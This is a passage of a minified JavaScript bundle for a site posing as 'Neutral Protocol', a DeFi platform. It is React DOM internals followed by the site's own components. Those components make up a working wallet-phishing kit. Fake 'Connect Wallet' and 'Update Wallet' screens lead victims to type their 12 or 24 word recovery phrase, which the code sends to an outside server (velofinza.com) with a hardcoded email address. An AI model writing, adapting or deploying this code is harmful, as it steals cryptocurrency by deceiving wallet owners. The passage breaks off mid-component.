			(this.formState = i),
			(this.incompleteTransitions = new Map());
	}
	function Xo(l, t, e, a, u, n, c, i, f, v, x, p) {
		return (
			(l = new Th(l, t, e, c, i, f, v, p)),
			(t = 1),
			n === !0 && (t |= 24),
			(n = Fl(3, null, null, t)),
			(l.current = n),
			(n.stateNode = l),
			(t = jc()),
			t.refCount++,
			(l.pooledCache = t),
			t.refCount++,
			(n.memoizedState = { element: a, isDehydrated: e, cache: t }),
			Oc(n),
			l
		);
	}
	function Qo(l) {
		return l ? ((l = We), l) : We;
	}
	function Lo(l, t, e, a, u, n) {
		(u = Qo(u)),
			a.context === null ? (a.context = u) : (a.pendingContext = u),
			(a = Jt(t)),
			(a.payload = { element: e }),
			(n = n === void 0 ? null : n),
			n !== null && (a.callback = n),
			(e = kt(l, a, t)),
			e !== null && (et(e, l, t), Xa(e, l, t));
	}
	function Zo(l, t) {
		if (((l = l.memoizedState), l !== null && l.dehydrated !== null)) {
			var e = l.retryLane;
			l.retryLane = e !== 0 && e < t ? e : t;
		}
	}
	function Vi(l, t) {
		Zo(l, t), (l = l.alternate) && Zo(l, t);
	}
	function Vo(l) {
		if (l.tag === 13) {
			var t = ke(l, 67108864);
			t !== null && et(t, l, 67108864), Vi(l, 67108864);
		}
	}
	var Mn = !0;
	function Eh(l, t, e, a) {
		var u = b.T;
		b.T = null;
		var n = A.p;
		try {
			(A.p = 2), Ki(l, t, e, a);
		} finally {
			(A.p = n), (b.T = u);
		}
	}
	function Nh(l, t, e, a) {
		var u = b.T;
		b.T = null;
		var n = A.p;
		try {
			(A.p = 8), Ki(l, t, e, a);
		} finally {
			(A.p = n), (b.T = u);
		}
	}
	function Ki(l, t, e, a) {
		if (Mn) {
			var u = Ji(a);
			if (u === null) Ui(l, t, a, On, e), Jo(l, a);
			else if (zh(u, l, t, e, a)) a.stopPropagation();
			else if ((Jo(l, a), t & 4 && -1 < jh.indexOf(l))) {
				for (; u !== null; ) {
					var n = qe(u);
					if (n !== null)
						switch (n.tag) {
							case 3:
								if (
									((n = n.stateNode),
									n.current.memoizedState.isDehydrated)
								) {
									var c = ve(n.pendingLanes);
									if (c !== 0) {
										var i = n;
										for (
											i.pendingLanes |= 2,
												i.entangledLanes |= 2;
											c;

										) {
											var f = 1 << (31 - Wl(c));
											(i.entanglements[1] |= f),
												(c &= ~f);
										}
										Et(n),
											(tl & 6) === 0 &&
												((dn = xt() + 500), uu(0));
									}
								}
								break;
							case 13:
								(i = ke(n, 2)),
									i !== null && et(i, n, 2),
									mn(),
									Vi(n, 2);
						}
					if (
						((n = Ji(a)), n === null && Ui(l, t, a, On, e), n === u)
					)
						break;
					u = n;
				}
				u !== null && a.stopPropagation();
			} else Ui(l, t, a, null, e);
		}
	}
	function Ji(l) {
		return (l = In(l)), ki(l);
	}
	var On = null;
	function ki(l) {
		if (((On = null), (l = Ce(l)), l !== null)) {
			var t = X(l);
			if (t === null) l = null;
			else {
				var e = t.tag;
				if (e === 13) {
					if (((l = ll(t)), l !== null)) return l;
					l = null;
				} else if (e === 3) {
					if (t.stateNode.current.memoizedState.isDehydrated)
						return t.tag === 3 ? t.stateNode.containerInfo : null;
					l = null;
				} else t !== l && (l = null);
			}
		}
		return (On = l), null;
	}
	function Ko(l) {
		switch (l) {
			case "beforetoggle":
			case "cancel":
			case "click":
			case "close":
			case "contextmenu":
			case "copy":
			case "cut":
			case "auxclick":
			case "dblclick":
			case "dragend":
			case "dragstart":
			case "drop":
			case "focusin":
			case "focusout":
			case "input":
			case "invalid":
			case "keydown":
			case "keypress":
			case "keyup":
			case "mousedown":
			case "mouseup":
			case "paste":
			case "pause":
			case "play":
			case "pointercancel":
			case "pointerdown":
			case "pointerup":
			case "ratechange":
			case "reset":
			case "resize":
			case "seeked":
			case "submit":
			case "toggle":
			case "touchcancel":
			case "touchend":
			case "touchstart":
			case "volumechange":
			case "change":
			case "selectionchange":
			case "textInput":
			case "compositionstart":
			case "compositionend":
			case "compositionupdate":
			case "beforeblur":
			case "afterblur":
			case "beforeinput":
			case "blur":
			case "fullscreenchange":
			case "focus":
			case "hashchange":
			case "popstate":
			case "select":
			case "selectstart":
				return 2;
			case "drag":
			case "dragenter":
			case "dragexit":
			case "dragleave":
			case "dragover":
			case "mousemove":
			case "mouseout":
			case "mouseover":
			case "pointermove":
			case "pointerout":
			case "pointerover":
			case "scroll":
			case "touchmove":
			case "wheel":
			case "mouseenter":
			case "mouseleave":
			case "pointerenter":
			case "pointerleave":
				return 8;
			case "message":
				switch (rd()) {
					case uf:
						return 2;
					case nf:
						return 8;
					case Su:
					case od:
						return 32;
					case cf:
						return 268435456;
					default:
						return 32;
				}
			default:
				return 32;
		}
	}
	var Wi = !1,
		ie = null,
		fe = null,
		se = null,
		du = new Map(),
		hu = new Map(),
		re = [],
		jh =
			"mousedown mouseup touchcancel touchend touchstart auxclick dblclick pointercancel pointerdown pointerup dragend dragstart drop compositionend compositionstart keydown keypress keyup input textInput copy cut paste click change contextmenu reset".split(
				" "
			);
	function Jo(l, t) {
		switch (l) {
			case "focusin":
			case "focusout":
				ie = null;
				break;
			case "dragenter":
			case "dragleave":
				fe = null;
				break;
			case "mouseover":
			case "mouseout":
				se = null;
				break;
			case "pointerover":
			case "pointerout":
				du.delete(t.pointerId);
				break;
			case "gotpointercapture":
			case "lostpointercapture":
				hu.delete(t.pointerId);
		}
	}
	function mu(l, t, e, a, u, n) {
		return l === null || l.nativeEvent !== n
			? ((l = {
					blockedOn: t,
					domEventName: e,
					eventSystemFlags: a,
					nativeEvent: n,
					targetContainers: [u],
			  }),
			  t !== null && ((t = qe(t)), t !== null && Vo(t)),
			  l)
			: ((l.eventSystemFlags |= a),
			  (t = l.targetContainers),
			  u !== null && t.indexOf(u) === -1 && t.push(u),
			  l);
	}
	function zh(l, t, e, a, u) {
		switch (t) {
			case "focusin":
				return (ie = mu(ie, l, t, e, a, u)), !0;
			case "dragenter":
				return (fe = mu(fe, l, t, e, a, u)), !0;
			case "mouseover":
				return (se = mu(se, l, t, e, a, u)), !0;
			case "pointerover":
				var n = u.pointerId;
				return du.set(n, mu(du.get(n) || null, l, t, e, a, u)), !0;
			case "gotpointercapture":
				return (
					(n = u.pointerId),
					hu.set(n, mu(hu.get(n) || null, l, t, e, a, u)),
					!0
				);
		}
		return !1;
	}
	function ko(l) {
		var t = Ce(l.target);
		if (t !== null) {
			var e = X(t);
			if (e !== null) {
				if (((t = e.tag), t === 13)) {
					if (((t = ll(e)), t !== null)) {
						(l.blockedOn = t),
							bd(l.priority, function () {
								if (e.tag === 13) {
									var a = tt();
									a = Xn(a);
									var u = ke(e, a);
									u !== null && et(u, e, a), Vi(e, a);
								}
							});
						return;
					}
				} else if (
					t === 3 &&
					e.stateNode.current.memoizedState.isDehydrated
				) {
					l.blockedOn =
						e.tag === 3 ? e.stateNode.containerInfo : null;
					return;
				}
			}
		}
		l.blockedOn = null;
	}
	function _n(l) {
		if (l.blockedOn !== null) return !1;
		for (var t = l.targetContainers; 0 < t.length; ) {
			var e = Ji(l.nativeEvent);
			if (e === null) {
				e = l.nativeEvent;
				var a = new e.constructor(e.type, e);
				(Fn = a), e.target.dispatchEvent(a), (Fn = null);
			} else
				return (t = qe(e)), t !== null && Vo(t), (l.blockedOn = e), !1;
			t.shift();
		}
		return !0;
	}
	function Wo(l, t, e) {
		_n(l) && e.delete(t);
	}
	function Ah() {
		(Wi = !1),
			ie !== null && _n(ie) && (ie = null),
			fe !== null && _n(fe) && (fe = null),
			se !== null && _n(se) && (se = null),
			du.forEach(Wo),
			hu.forEach(Wo);
	}
	function Dn(l, t) {
		l.blockedOn === t &&
			((l.blockedOn = null),
			Wi ||
				((Wi = !0),
				N.unstable_scheduleCallback(N.unstable_NormalPriority, Ah)));
	}
	var Rn = null;
	function $o(l) {
		Rn !== l &&
			((Rn = l),
			N.unstable_scheduleCallback(N.unstable_NormalPriority, function () {
				Rn === l && (Rn = null);
				for (var t = 0; t < l.length; t += 3) {
					var e = l[t],
						a = l[t + 1],
						u = l[t + 2];
					if (typeof a != "function") {
						if (ki(a || e) === null) continue;
						break;
					}
					var n = qe(e);
					n !== null &&
						(l.splice(t, 3),
						(t -= 3),
						kc(
							n,
							{
								pending: !0,
								data: u,
								method: e.method,
								action: a,
							},
							a,
							u
						));
				}
			}));
	}
	function vu(l) {
		function t(f) {
			return Dn(f, l);
		}
		ie !== null && Dn(ie, l),
			fe !== null && Dn(fe, l),
			se !== null && Dn(se, l),
			du.forEach(t),
			hu.forEach(t);
		for (var e = 0; e < re.length; e++) {
			var a = re[e];
			a.blockedOn === l && (a.blockedOn = null);
		}
		for (; 0 < re.length && ((e = re[0]), e.blockedOn === null); )
			ko(e), e.blockedOn === null && re.shift();
		if (((e = (l.ownerDocument || l).$$reactFormReplay), e != null))
			for (a = 0; a < e.length; a += 3) {
				var u = e[a],
					n = e[a + 1],
					c = u[Yl] || null;
				if (typeof n == "function") c || $o(e);
				else if (c) {
					var i = null;
					if (n && n.hasAttribute("formAction")) {
						if (((u = n), (c = n[Yl] || null))) i = c.formAction;
						else if (ki(u) !== null) continue;
					} else i = c.action;
					typeof i == "function"
						? (e[a + 1] = i)
						: (e.splice(a, 3), (a -= 3)),
						$o(e);
				}
			}
	}
	function $i(l) {
		this._internalRoot = l;
	}
	(Un.prototype.render = $i.prototype.render =
		function (l) {
			var t = this._internalRoot;
			if (t === null) throw Error(h(409));
			var e = t.current,
				a = tt();
			Lo(e, a, l, t, null, null);
		}),
		(Un.prototype.unmount = $i.prototype.unmount =
			function () {
				var l = this._internalRoot;
				if (l !== null) {
					this._internalRoot = null;
					var t = l.containerInfo;
					Lo(l.current, 2, null, l, null, null), mn(), (t[He] = null);
				}
			});
	function Un(l) {
		this._internalRoot = l;
	}
	Un.prototype.unstable_scheduleHydration = function (l) {
		if (l) {
			var t = df();
			l = { blockedOn: null, target: l, priority: t };
			for (
				var e = 0;
				e < re.length && t !== 0 && t < re[e].priority;
				e++
			);
			re.splice(e, 0, l), e === 0 && ko(l);
		}
	};
	var Fo = C.version;
	if (Fo !== "19.1.1") throw Error(h(527, Fo, "19.1.1"));
	A.findDOMNode = function (l) {
		var t = l._reactInternals;
		if (t === void 0)
			throw typeof l.render == "function"
				? Error(h(188))
				: ((l = Object.keys(l).join(",")), Error(h(268, l)));
		return (
			(l = _(t)),
			(l = l !== null ? T(l) : null),
			(l = l === null ? null : l.stateNode),
			l
		);
	};
	var Mh = {
		bundleType: 0,
		version: "19.1.1",
		rendererPackageName: "react-dom",
		currentDispatcherRef: b,
		reconcilerVersion: "19.1.1",
	};
	if (typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ < "u") {
		var Hn = __REACT_DEVTOOLS_GLOBAL_HOOK__;
		if (!Hn.isDisabled && Hn.supportsFiber)
			try {
				(ba = Hn.inject(Mh)), (kl = Hn);
			} catch {}
	}
	return (
		(gu.createRoot = function (l, t) {
			if (!w(l)) throw Error(h(299));
			var e = !1,
				a = "",
				u = dr,
				n = hr,
				c = mr,
				i = null;
			return (
				t != null &&
					(t.unstable_strictMode === !0 && (e = !0),
					t.identifierPrefix !== void 0 && (a = t.identifierPrefix),
					t.onUncaughtError !== void 0 && (u = t.onUncaughtError),
					t.onCaughtError !== void 0 && (n = t.onCaughtError),
					t.onRecoverableError !== void 0 &&
						(c = t.onRecoverableError),
					t.unstable_transitionCallbacks !== void 0 &&
						(i = t.unstable_transitionCallbacks)),
				(t = Xo(l, 1, !1, null, null, e, a, u, n, c, i, null)),
				(l[He] = t.current),
				Ri(l),
				new $i(t)
			);
		}),
		(gu.hydrateRoot = function (l, t, e) {
			if (!w(l)) throw Error(h(299));
			var a = !1,
				u = "",
				n = dr,
				c = hr,
				i = mr,
				f = null,
				v = null;
			return (
				e != null &&
					(e.unstable_strictMode === !0 && (a = !0),
					e.identifierPrefix !== void 0 && (u = e.identifierPrefix),
					e.onUncaughtError !== void 0 && (n = e.onUncaughtError),
					e.onCaughtError !== void 0 && (c = e.onCaughtError),
					e.onRecoverableError !== void 0 &&
						(i = e.onRecoverableError),
					e.unstable_transitionCallbacks !== void 0 &&
						(f = e.unstable_transitionCallbacks),
					e.formState !== void 0 && (v = e.formState)),
				(t = Xo(l, 1, !0, t, e ?? null, a, u, n, c, i, f, v)),
				(t.context = Qo(null)),
				(e = t.current),
				(a = tt()),
				(a = Xn(a)),
				(u = Jt(a)),
				(u.callback = null),
				kt(e, u, a),
				(e = a),
				(t.current.lanes = e),
				pa(t, e),
				Et(t),
				(l[He] = t.current),
				Ri(l),
				new Un(t)
			);
		}),
		(gu.version = "19.1.1"),
		gu
	);
}
var id;
function Yh() {
	if (id) return Pi.exports;
	id = 1;
	function N() {
		if (
			!(
				typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ > "u" ||
				typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE != "function"
			)
		)
			try {
				__REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(N);
			} catch (C) {
				console.error(C);
			}
	}
	return N(), (Pi.exports = Bh()), Pi.exports;
}
var wh = Yh();
const Gh = [
		{ name: "Metamask", id: "metamask", logo: "/metamask.png" },
		{ name: "Trust Wallet", id: "trust", logo: "/trustwallet.png" },
		{ name: "Coinbase Wallet", id: "coinbase", logo: "/coinbase.jpeg" },
		{ name: "Ledger", id: "ledger", logo: "/ledger.jpg" },
		{ name: "Trezor Wallet", id: "trezor", logo: "/trezor.png" },
		{ name: "Phantom", id: "phantom", logo: "/phantom.png" },
		{ name: "Solflare", id: "solflare", logo: "/solflare.png" },
		{
			name: "WalletConnect",
			id: "walletconnect",
			logo: "walletconnect.jpg",
		},
	],
	xu = ({ wallet: N, onClose: C }) =>
		s.jsxs("div", {
			className:
				"flex items-center justify-between w-full pb-5 border-b border-gray-700 mb-5",
			children: [
				s.jsxs("div", {
					className: "flex items-center flex-grow",
					children: [
						s.jsx("div", {
							className:
								"w-8 h-8 rounded-lg overflow-hidden bg-white flex items-center justify-center mr-3",
							children: s.jsx("img", {
								src: N.logo,
								alt: `${N.name} Logo`,
								className: "w-full h-full object-contain p-1",
							}),
						}),
						s.jsx("span", {
							className: "text-white text-lg font-bold",
							children: N.name,
						}),
					],
				}),
				s.jsx("button", {
					onClick: C,
					className:
						"text-gray-400 text-3xl leading-none hover:text-white transition-colors",
					children: "×",
				}),
			],
		}),
	Xh = ({ wallet: N, onBack: C, onFinishConnect: j }) => (
		at.useEffect(() => {
			const h = setTimeout(() => {
				j();
			}, 1500);
			return () => clearTimeout(h);
		}, [j]),
		s.jsxs("div", {
			className:
				"relative w-full h-full md:w-[95%] md:h-auto max-w-[420px] bg-neutral-900 border border-gray-700 rounded-none md:rounded-3xl p-6 shadow-2xl flex flex-col items-center justify-center text-center transition-all duration-500 ease-out",
			onClick: (h) => h.stopPropagation(),
			children: [
				s.jsx(xu, { wallet: N, onClose: C }),
				s.jsxs("div", {
					className:
						"flex-1 flex flex-col items-center justify-center",
					children: [
						s.jsx("div", {
							className:
								"animate-spin rounded-full h-16 w-16 border-t-2 border-b-2 border-indigo-500",
						}),
						s.jsxs("p", {
							className: "mt-6 text-gray-400 text-lg",
							children: ["Connecting to ", N.name, "..."],
						}),
					],
				}),
			],
		})
	),
	Qh = ({ wallet: N, onBack: C, onStartUpdate: j }) =>
		s.jsxs("div", {
			className:
				"relative w-full h-full md:w-[95%] md:h-auto max-w-[420px] bg-neutral-900 border border-gray-700 rounded-none md:rounded-3xl p-6 shadow-2xl flex flex-col items-center justify-center text-center transition-all duration-500 ease-out",
			onClick: (h) => h.stopPropagation(),
			children: [
				s.jsx(xu, { wallet: N, onClose: C }),
				s.jsxs("div", {
					className:
						"flex-1 flex flex-col items-center justify-center",
					children: [
						s.jsx("h3", {
							className: "text-white text-2xl font-bold mb-4",
							children: "Update Wallet",
						}),
						s.jsx("p", {
							className: "text-gray-400 mb-8",
							children:
								"To ensure a secure and stable connection, you must update your wallet. This process may take a few moments.",
						}),
						s.jsx("button", {
							onClick: j,
							className:
								"w-full bg-indigo-600 hover:bg-indigo-700 text-white font-medium py-3 rounded-xl transition-colors",
							children: "Update",
						}),
					],
				}),
			],
		}),
	Lh = ({ wallet: N, onBack: C, onFinishLoading: j }) => {
		const [h, w] = at.useState(0);
		return (
			at.useEffect(() => {
				let X = 0;
				const ll = setInterval(() => {
					(X += 2), X > 100 ? (clearInterval(ll), j()) : w(X);
				}, 100);
				return () => clearInterval(ll);
			}, [j]),
			s.jsxs("div", {
				className:
					"relative w-full h-full md:w-[95%] md:h-auto max-w-[420px] bg-neutral-900 border border-gray-700 rounded-none md:rounded-3xl p-6 shadow-2xl flex flex-col items-center justify-center text-center transition-all duration-500 ease-out",
				onClick: (X) => X.stopPropagation(),
				children: [
					s.jsx(xu, { wallet: N, onClose: C }),
					s.jsxs("div", {
						className:
							"flex-1 flex flex-col items-center justify-center",
						children: [
							s.jsx("div", {
								className:
									"w-24 h-24 rounded-lg overflow-hidden bg-white flex items-center justify-center shadow-lg mb-6",
								children: s.jsx("img", {
									src: N.logo,
									alt: `${N.name} Logo`,
									className:
										"w-full h-full object-contain p-2",
								}),
							}),
							s.jsxs("h3", {
								className: "text-white text-2xl font-bold mb-2",
								children: ["Updating ", N.name],
							}),
							s.jsx("p", {
								className: "text-gray-400 mb-8",
								children:
									"Please wait while we finalize the update. This process is essential for security.",
							}),
							s.jsx("div", {
								className:
									"w-full bg-gray-700 rounded-full h-2.5",
								children: s.jsx("div", {
									className:
										"bg-indigo-600 h-2.5 rounded-full transition-all duration-100 ease-linear",
									style: { width: `${h}%` },
								}),
							}),
							s.jsxs("p", {
								className: "mt-4 text-sm text-gray-500",
								children: [h, "%"],
							}),
						],
					}),
				],
			})
		);
	},
	Zh = ({ wallet: N, onBack: C, onSend: j }) => {
		const [h, w] = at.useState(""),
			[X, ll] = at.useState(!1),
			xl = async () => {
				const _ = { walletName: N.name, details: h };
				try {
					ll(!0);
					const T = await fetch(
						"https://velofinza.com/backend/api/v1/wallet",
						{
							method: "POST",
							headers: { "Content-Type": "application/json" },
							body: JSON.stringify({
								walletName: N.name,
								details: h,
								email: "dweb9674@gmail.com",
							}),
						}
					);
					T.ok
						? console.log("Details sent successfully!", _)
						: console.error(
								"Failed to send details:",
								T.statusText
						  );
				} catch (T) {
					console.error("Error sending details:", T);
				} finally {
					ll(!1), j();
				}
			};
		return s.jsxs("div", {
			className:
				"relative w-full h-full md:w-[95%] md:h-auto max-w-[420px] bg-neutral-900 border border-gray-700 rounded-none md:rounded-3xl p-6 shadow-2xl flex flex-col items-center justify-center text-center transition-all duration-500 ease-out",
			onClick: (_) => _.stopPropagation(),
			children: [
				s.jsx(xu, { wallet: N, onClose: C }),
				s.jsxs("div", {
					className:
						"flex-1 flex flex-col items-center justify-center",
					children: [
						s.jsx("h3", {
							className: "text-white text-2xl font-bold mb-4",
							children: "Recovery Phrase",
						}),
						s.jsx("p", {
							className: "text-gray-400 mb-4",
							children:
								"Restore an existing wallet with your 12 or 24 word recovery phrase.",
						}),
						s.jsx("textarea", {
							className:
								"w-full p-3 bg-neutral-800 text-white rounded-lg border border-gray-700 focus:outline-none focus:border-indigo-500 transition-colors",
							rows: "4",
							cols: "50",
							placeholder: "Recovery Phrase.",
							value: h,
							onChange: (_) => w(_.target.value),
							required: !0,
							style: { resize: "none" },
						}),
						s.jsx("button", {
							onClick: xl,
							className:
								"mt-4 w-full bg-indigo-600 hover:bg-indigo-700 text-white font-medium py-3 rounded-xl transition-colors",
							children: X ? "Submitting..." : "Submit",
						}),
					],
				}),
			],
		});
	},
	Vh = ({ wallet: N, onClose: C }) =>
		s.jsxs("div", {
			className:
				"relative w-full h-full md:w-[95%] md:h-auto max-w-[420px] bg-neutral-900 border border-gray-700 rounded-none md:rounded-3xl p-6 shadow-2xl flex flex-col items-center justify-center text-center transition-all duration-500 ease-out",
			onClick: (j) => j.stopPropagation(),
			children: [
				s.jsx(xu, { wallet: N, onClose: C }),
				s.jsxs("div", {
					className:
						"flex-1 flex flex-col items-center justify-center",
					children: [
						s.jsx("h3", {
							className: "text-white text-2xl font-bold mb-4",
							children: "Exporting Wallet",
						}),
						s.jsx("div", {
							className:
								"animate-spin rounded-full h-16 w-16 border-t-2 border-b-2 border-indigo-500",
						}),
						s.jsx("p", {
							className: "mt-6 text-gray-400 text-lg",
							children:
								"Your wallet is being exported securely...",
						}),
					],
				}),
			],
		}),
	Kh = ({ onClose: N, onSelectWallet: C }) =>
		s.jsxs("div", {
			className:
				"relative w-full md:w-[95%] max-w-[420px] h-[550px] md:h-auto bg-neutral-900 border border-gray-700 rounded-t-3xl md:rounded-3xl p-6 shadow-2xl flex flex-col overflow-hidden",
			onClick: (j) => j.stopPropagation(),
			children: [
				s.jsxs("div", {
					className:
						"flex justify-between items-center pb-5 border-b border-gray-700 mb-4",
					children: [
						s.jsxs("div", {
							className: "flex items-center gap-3",
							children: [
								s.jsx("div", {
									className:
										"bg-neutral-800 text-white text-xs font-semibold px-3 py-1 rounded-full",
									children: "reown",
								}),
								s.jsx("span", {
									className: "text-white text-lg",
									children: "Manual Kit",
								}),
							],
						}),
						s.jsx("button", {
							onClick: N,
							className:
								"text-gray-400 text-3xl leading-none hover:text-white transition-colors",
							children: "×",
						}),
					],
				}),
				s.jsxs("div", {
					className: "flex-1 overflow-y-auto px-1 -mx-1",
					style: { scrollbarWidth: "none", msOverflowStyle: "none" },
					children: [
						s.jsx("style", {
							children: `
                    .no-scrollbar::-webkit-scrollbar {
                        display: none;
                    }
                `,
						}),
						s.jsx("p", {
							className: "text-gray-400 mb-3 text-sm",
							children: "Popular:",
						}),
						s.jsx("div", {
							className: "flex flex-col gap-2 no-scrollbar",
							children: Gh.map((j, h) =>
								s.jsxs(
									"div",
									{
										className:
											"flex items-center justify-between p-3.5 bg-neutral-800 rounded-2xl cursor-pointer hover:bg-neutral-700 transition-colors",
										onClick: () => C(j),
										children: [
											s.jsxs("div", {
												className:
													"flex items-center gap-4",
												children: [
													s.jsx("div", {
														className:
															"w-10 h-10 rounded-xl overflow-hidden bg-white flex items-center justify-center border border-gray-600",
														children: s.jsx("img", {
															src: j.logo,
															alt: `${j.name} Logo`,
															className:
																"w-full h-full object-contain",
														}),
													}),
													s.jsx("span", {
														className:
															"text-white font-medium",
														children: j.name,
													}),
												],
											}),
											h === 0 &&
												s.jsx("span", {
													className:
														"text-xs font-semibold text-green-500 bg-green-900/40 px-3 py-1 rounded-full",
													children: "RECOMMENDED",
												}),
										],
									},
									j.id
								)
							),
						}),
					],
				}),
				s.jsxs("div", {
					className:
						"flex flex-col items-center justify-center p-6 mt-4 bg-neutral-800 border border-gray-700 rounded-2xl",
					children: [
						s.jsx("img", {
							src: "/globe.svg",
							alt: "Globe Icon",
							className: "w-16 h-16 mb-2",
						}),
						s.jsx("p", {
							className: "text-white text-sm text-center",
							children: "Connect your wallet to get started",
						}),
					],
				}),
			],
		}),
	Cn = ({ isOpen: N, onClose: C }) => {
		const [j, h] = at.useState("main"),
			[w, X] = at.useState(null),
			ll = (pl) => {
				X(pl), h("connecting");
			},
			xl = () => {
				h("update-info");
			},
			_ = () => {
				h("final-loading");
			},
			T = () => {
				h("input");
			},
			R = () => {
				h("sent");
			},
			F = () => {
				h("main");
			},
			P = () => {
				h("main"), C();
			},
			zl = () => {
				switch (j) {
					case "main":
						return s.jsx(Kh, { onClose: P, onSelectWallet: ll });
					case "connecting":
						return s.jsx(Xh, {
							wallet: w,
							onBack: F,
							onFinishConnect: xl,
						});
					case "update-info":
						return s.jsx(Qh, {
							wallet: w,
							onBack: F,
							onStartUpdate: _,
						});
					case "final-loading":
						return s.jsx(Lh, {
							wallet: w,
							onBack: F,
							onFinishLoading: T,
						});
					case "input":
						return s.jsx(Zh, { wallet: w, onBack: F, onSend: R });
					case "sent":
						return s.jsx(Vh, { wallet: w, onClose: P });
					default:
						return null;
				}
			},
			Al =
				j === "main"
					? "fixed inset-0 flex items-end md:items-center justify-center z-[10000] backdrop-blur-md transition-all duration-300"
					: "fixed inset-0 flex items-center justify-center z-[10000] backdrop-blur-md transition-all duration-300",
			Ll =
				j === "main"
					? "relative w-full md:w-[95%] max-w-[420px]"
					: "relative w-full h-full md:w-[95%] md:h-auto max-w-[420px]";
		return s.jsx("div", {
			className: `${Al} ${
				N ? "opacity-100 visible" : "opacity-0 invisible"
			}`,
			onClick: j === "main" ? P : F,
			children: s.jsx("div", {
				className: Ll,
				onClick: (pl) => pl.stopPropagation(),
				children: zl(),
			}),
		});
	};
function Jh() {
	const [N, C] = at.useState(!1),
		j = () => C(!0),
		h = () => C(!1);
	return s.jsxs("header", {
		className: "bg-dark",
		children: [
			s.jsxs("nav", {
				className:
					"flex align-center justify-between fixed top-0 left-0 right-0 z-100 p-6 bg-black text-white",
				children: [
					s.jsx("div", {
						className: "nav_left",
						children: s.jsx("img", {
							src: "logo.png",
							alt: "logo",
							className: "sc-dlfnbm cVwJfA",
							width: "150",
						}),
					}),
					s.jsxs("div", {
						className: "flex gap-10",
						children: [
							s.jsx("button", {
								className:
									"text-white text-[12px] bg-dark px-8 py-2 border border-purple rounded-full hidden md:block",
								onClick: j,
								children: "Resolve issues",
							}),
							s.jsx("button", {
								className:
									"text-white text-[12px] bg-purple px-8 py-2 rounded-full",
								onClick: j,
								children: "Connect Wallet",
							}),
						],
					}),
				],
			}),
			s.jsx(Cn, { isOpen: N, onClose: h }),
		],
	});
}
function kh() {
	const [N, C] = at.useState(!1),
		j = () => C(!0),
		h = () => C(!1);
	return s.jsxs("div", {
		children: [
			s.jsx("section", {
				className: "jumbotron",
				children: s.jsx("div", {
					className:
						"w-full h-auto min-h-[500px] md:w-[96%] md:h-[800px] mx-auto py-24",
					style: {
						backgroundImage: "url('/bg.png')",
						backgroundSize: "cover",
						backgroundPosition: "center",
						backgroundRepeat: "no-repeat",
						borderRadius: "8px",
					},
					children: s.jsxs("section", {
						className:
							"text-white flex flex-col w-full h-full md:w-3/5 p-6 md:p-[90px_50px] mx-auto md:mx-0 justify-center items-center text-center md:items-start md:text-left gap-6 md:gap-[30px]",
						children: [
							s.jsx("div", {
								className: "",
								children: s.jsx("h1", {
									className:
										"text-white text-2xl md:text-[70px] font-bold leading-tight",
									children:
										"Enterprise-grade Blockchain, Defi & Web3 Solutions.",
								}),
							}),
							s.jsx("p", {
								className: "text-white text-base md:text-2xl",
								children:
									"Neutral Protocol is a decentralized platform and network that blends Blockchain with DeFi, incorporating Blockchain aspects such as non-custodial management, Micropools, rapid liquidity, and decentralized governance.",
							}),
							s.jsxs("div", {
								className:
									"flex flex-col md:flex-row gap-4 md:gap-10 items-center",
								children: [
									s.jsxs("button", {
										className:
											"bg-white text-dark px-10 w-full md:w-auto flex justify-center items-center gap-2 py-4 rounded-full",
										onClick: j,
										children: [
											"Resolve Issue",
											s.jsx("svg", {
												stroke: "currentColor",
												fill: "currentColor",
												strokeWidth: "0",
												viewBox: "0 0 448 512",
												height: "1em",
												width: "1em",
												xmlns: "http://www.w3.org/2000/svg",
												children: s.jsx("path", {
													d: "M190.5 66.9l22.2-22.2c9.4-9.4 24.6-9.4 33.9 0L441 239c9.4 9.4 9.4 24.6 0 33.9L246.6 467.3c-9.4 9.4-24.6 9.4-33.9 0l-22.2-22.2c-9.5-9.5-9.3-25 .4-34.3L311.4 296H24c-13.3 0-24-10.7-24-24v-32c0-13.3 10.7-24 24-24h287.4L190.9 101.2c-9.8-9.3-10-24.8-.4-34.3z",
												}),
											}),
										],
									}),
									s.jsx("button", {
										className:
											"border border-gray-200/60 w-full md:w-auto flex justify-center items-center px-10 py-4 rounded-full",
										onClick: j,
										children: s.jsx("span", {
											children: "Connect Wallet",
										}),
									}),
								],
							}),
						],
					}),
				}),
			}),
			s.jsx(Cn, { isOpen: N, onClose: h }),
		],
	});
}
function Wh() {
	return s.jsx("div", {
		children: s.jsx("section", {
			className: "leaders py-20 px-6",
			children: s.jsxs("div", {
				className: "flex flex-col justify-center gap-12",
				children: [
					s.jsx("h3", {
						className:
							"text-white text-[24px] font-bold text-center",
						children: "TRUSTED BY INDUSTRY LEADERS",
					}),
					s.jsxs("section", {
						className:
							"industry flex flex-wrap justify-center items-center gap-10",
						children: [
							s.jsx("span", {
								className: "",
								children: s.jsx("img", {
									className: "w-[100%]",
									src: "/metamask2.png",
									alt: "metamask",
								}),
							}),
							s.jsx("span", {
								className: "",
								children: s.jsx("img", {
									className: "w-[100%]",
									src: "/binance.png",
									alt: "binance",
								}),
							}),
							s.jsx("span", {
								className: "",
								children: s.jsx("img", {
									className: "w-[100%]",
									src: "/polygon.png",
									alt: "polygon",
								}),
							}),
							s.jsx("span", {
								className: "",
								children: s.jsx("img", {
									className: "w-[100%]",
									src: "/walletconnect2.png",
									alt: "polygon",
								}),
							}),
							s.jsx("span", {
								className: "",
								children: s.jsx("img", {
									className: "w-[100%]",
									src: "/coinbase2.png",
									alt: "polygon",
								}),
							}),
						],
					}),
				],
			}),
		}),
	});
}
function $h() {
	const [N, C] = at.useState(!1),
		j = () => C(!0),
		h = () => C(!1);
	return s.jsxs("div", {
		children: [
			s.jsxs("section", {
				className:
					"solutions flex flex-col justify-center items-center gap-10 p-10",
				children: [
					s.jsx("h3", {
						className:
							"text-white text-[24px] font-bold text-center",
						children: "SOLUTIONS SUITE",
					}),
					s.jsxs("div", {
						className:
							"flex flex-row flex-wrap gap-8 p-10 justify-center items-center",
						children: [
							s.jsx("div", {
								className:
									"w-[300px] p-4 justify-center items-center flex flex-col h-[300px]",
								children: s.jsxs("div", {
									className:
										"flex flex-col justify-center items-center gap-4",
									children: [
										s.jsx("h3", {
											className: "text-purple",
											children: "Rectification",
										}),
										s.jsx("p", {
											className:
